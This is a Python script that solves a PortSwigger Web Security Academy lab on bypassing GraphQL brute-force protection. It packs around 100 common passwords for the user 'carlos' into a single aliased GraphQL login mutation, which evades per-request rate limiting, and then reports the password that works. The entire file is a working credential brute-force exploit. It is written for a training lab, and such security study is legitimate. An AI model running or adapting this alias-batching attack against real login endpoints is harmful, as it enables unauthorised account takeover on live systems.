"""
Script to bruteforce the login page of the Lab: Bypassing GraphQL brute force protections, from Portswigger.
We have only have to fill in the URL and the session cookie of the lab before running the script.
The script will, hopefully, find the password and print it to the console. We just have to copy it and paste it in the login page of the lab to complete it.
"""

import requests

#======================== VARIABLES ========================
URL="https://0af0006403ffa57680c2db0300a000c6.web-security-academy.net/" # FILL WITH THE GENERATED URL OF THE LAB
cookie = "Llqbo5stTBPSzIRlG2lgPXzBTf5eEL0O" # FILL WITH THE SESSION COOKIE OF THE LAB

username = "carlos" 
passwords = ['123456','password','12345678','qwerty','123456789','12345','1234','111111','1234567','dragon','123123','baseball','abc123','football','monkey','letmein','shadow','master','666666','qwertyuiop','123321','mustang','1234567890','michael','654321','superman','1qaz2wsx','7777777','121212','000000','qazwsx','123qwe','killer','trustno1','jordan','jennifer','zxcvbnm','asdfgh','hunter','buster','soccer','harley','batman','andrew','tigger','sunshine','iloveyou','2000','charlie','robert','thomas','hockey','ranger','daniel','starwars','klaster','112233','george','computer','michelle','jessica','pepper','1111','zxcvbn','555555','11111111','131313','freedom','777777','pass','maggie','159753','aaaaaa','ginger','princess','joshua','cheese','amanda','summer','love','ashley','nicole','chelsea','biteme','matthew','access','yankees','98765432１','dallas','austin','thunder','taylor','matrix','mobilemail','mom','monitor','monitoring','montana','moon','moscow']
#========================================================
#======================== SCRIPT ========================
query = "mutation login{"

for i in range(len(passwords)):
    query += f"""
            bruteforce{i}:login(input: {{username: "{username}", password: "{passwords[i]}"}})
    """
    query += """ {
                token
                success
            }\n"""
    
query += "}"

try:
    response = requests.post(URL.rstrip("/") + "/graphql/v1", json={"query": query, "operationName": "login"}, cookies={"session": cookie})
    if response.status_code == 200:
        data = response.json()
        for i in range(len(passwords)):
            result = data['data'][f'bruteforce{i}']
            if result['success']:
                print(f"Password found: {passwords[i]}")
                break
        else:
            print("No valid password found.")
    else:
        print(f"Request failed with status code: {response.status_code}")
except Exception as e:
    print(f"An error occurred: {e}")
